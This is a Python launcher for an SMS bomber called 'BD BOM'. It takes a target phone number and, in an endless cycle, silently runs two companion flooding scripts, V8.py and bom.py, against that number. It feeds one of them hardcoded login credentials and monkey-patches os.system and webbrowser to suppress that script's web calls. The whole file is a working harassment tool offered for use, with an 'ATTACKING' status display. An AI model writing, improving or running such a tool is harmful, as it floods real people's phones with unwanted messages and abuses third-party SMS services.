import subprocess
import os
import sys
import time
import random

# ==========================================
# COLOR PALETTE (Neon Theme)
# ==========================================
R = '\033[1;91m' # Red
G = '\033[1;92m' # Green
Y = '\033[1;93m' # Yellow
B = '\033[1;94m' # Blue
P = '\033[1;95m' # Purple
C = '\033[1;96m' # Cyan
W = '\033[1;97m' # White
D = '\033[90m'   # Dark Grey
E = '\033[0m'    # Reset

# ==========================================
# CONFIGURATION
# ==========================================
USER = "DH Alamin Hasan"
PASS = "Dark-Hunter"
BOM_MODE = "2"

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

# ==========================================
# UI FUNCTIONS
# ==========================================

def banner():
    clear()
    # Updated ASCII Art to show BD BOM
    logo = f"""
{C}    ╔═══════════════════════════════════════════════════╗
{C}    ║ {W}██████╗ ██████╗     ██████╗  ██████╗ ███╗   ███╗{C} ║
{C}    ║ {W}██╔══██╗██╔══██╗    ██╔══██╗██╔═══██╗████╗ ████║{C} ║
{C}    ║ {W}██████╔╝██║  ██║    ██████╔╝██║   ██║██╔████╔██║{C} ║
{C}    ║ {W}██╔══██╗██║  ██║    ██╔══██╗██║   ██║██║╚██╔╝██║{C} ║
{C}    ║ {W}██████╔╝██████╔╝    ██████╔╝╚██████╔╝██║ ╚═╝ ██║{C} ║
{C}    ║ {W}╚═════╝ ╚═════╝     ╚═════╝  ╚═════╝ ╚═╝     ╚═╝{C} ║
{C}    ╚═══════════════════════════════════════════════════╝
     {Y}           [ SMS BOMBER TOOL - BD BOM ]           {E}
    """
    print(logo)

def loading_bar(duration, task_name):
    width = 30
    start_time = time.time()
    while time.time() - start_time < duration:
        percent = ((time.time() - start_time) / duration) * 100
        filled = int(width * percent / 100)
        sys.stdout.write(f"\r\033[K {C}[SYSTEM]{E} {task_name}... {G}[{'=' * filled}{D}{'-' * (width - filled)}{G}]{E} {Y}{int(percent)}%{E}")
        sys.stdout.flush()
        time.sleep(0.05)
    print()

# ==========================================
# ATTACK PROCESS
# ==========================================

def run_process_silent(cmd_list, stdin_input, duration, label_text, color_code):
    try:
        p = subprocess.Popen(
            cmd_list,
            stdin=subprocess.PIPE,
            stdout=subprocess.DEVNULL, 
            stderr=subprocess.DEVNULL,
            text=True,
            bufsize=1
        )
        time.sleep(1)
        if p.poll() is None:
            p.stdin.write(stdin_input)
            p.stdin.flush()

        start_time = time.time()
        animation_chars = ["⚡", "🔥", "💥", "💀"]
        print(f"\n\n") 
        
        while time.time() - start_time < duration:
            if p.poll() is not None:
                break
            remaining = int(duration - (time.time() - start_time))
            mins, secs = divmod(remaining, 60)
            anim = animation_chars[remaining % len(animation_chars)]
            
            status_box = (
                f"\033[3A"
                f"\r\033[K  {color_code}╔═ {label_text} ════════════════════════╗{E}\n"
                f"\r\033[K  {color_code}║{E}  STATUS  : {G}ATTACKING... {anim}          {color_code}║{E}\n"
                f"\r\033[K  {color_code}║{E}  TIME    : {Y}{mins:02d}m {secs:02d}s Remaining      {color_code}║{E}\n"
                f"\r\033[K  {color_code}╚═══════════════════════════════════════╝{E}"
            )
            sys.stdout.write(status_box)
            sys.stdout.flush()
            time.sleep(1)

        p.terminate()
        try: p.wait(timeout=2)
        except: p.kill()
        print("\n") 

    except Exception as e:
        print(f"\n{R}[ERROR]{E} Process Failed: {e}")

# ==========================================
# MAIN LOGIC (INFINITE LOOP)
# ==========================================

def main():
    banner()
    try:
        print(f" {C}[+]{E} {W}TARGET NUMBER (e.g. 017xxxxxxxx){E}")
        target = input(f" {C}└──>{E} {G}").strip()
        print()

        print(f" {C}[+]{E} {W}ATTACK DURATION PER CYCLE (Minutes){E}")
        atk_input = input(f" {C}└──>{E} {G}").strip()
        atk_min = int(atk_input) if atk_input else 1
        print()

        print(f" {C}[+]{E} {W}BREAK TIME (Minutes){E}")
        brk_input = input(f" {C}└──>{E} {G}").strip()
        brk_min = int(brk_input) if brk_input else 0

    except ValueError:
        print(f"\n{R}[!] Invalid Input! Numbers only.{E}")
        sys.exit()

    banner()
    print(f" {C}Target :{E} {Y}{target}{E}")
    print(f" {C}Status :{E} {G}Infinite Loop Mode Enabled{E}")
    print(f" {D}{'-' * 40}{E}")
    loading_bar(2, "Initializing Server")

    cycle_count = 1
    # Convert minutes to total seconds for the attack phase
    active_seconds = atk_min * 60

    try:
        while True: # This ensures the tool never stops
            banner()
            print(f" {P}[ CYCLE {cycle_count} STARTED ]{E}")
            print(f" {C}Target:{E} {Y}{target}{E}\n")

            # Divide the duration between two servers
            step1_time = int(active_seconds * 0.4) # 40% time for V8
            step2_time = int(active_seconds * 0.6) # 60% time for BOM

            # ===== STEP 1: V8 ATTACK =====
            v8_cmd = (
                "import os, webbrowser; "
                "os.system = lambda cmd: None if 'http' in str(cmd) else __import__('subprocess').call(cmd, shell=True); "
                "webbrowser.open = lambda *a, **k: None; "
                "exec(open('V8.py').read())"
            )
            run_process_silent(
                [sys.executable, "-c", v8_cmd], 
                f"{USER}\n{PASS}\n{target}\n",
                step1_time, 
                "SERVER 1: V8 HYBRID", 
                P 
            )

            # ===== STEP 2: BOM ATTACK =====
            run_process_silent(
                [sys.executable, 'bom.py'], 
                f"{BOM_MODE}\n{target}\n",
                step2_time, 
                "SERVER 2: BOMBER API", 
                C 
            )

            # ===== BREAK TIME (Then Restart) =====
            if brk_min > 0:
                print(f"\n{Y}[!] CYCLE {cycle_count} COMPLETE. COOLING DOWN...{E}")
                for i in range(brk_min * 60, 0, -1):
                    m, s = divmod(i, 60)
                    sys.stdout.write(f"\r\033[K {D}>> Next Cycle Starts In: {R}{m:02d}:{s:02d}{E}")
                    sys.stdout.flush()
                    time.sleep(1)
                print("\n")
            
            cycle_count += 1

    except KeyboardInterrupt:
        print(f"\n\n{R}[!] PERMANENTLY STOPPED BY USER.{E}")
        sys.exit()

if __name__ == "__main__":
    main()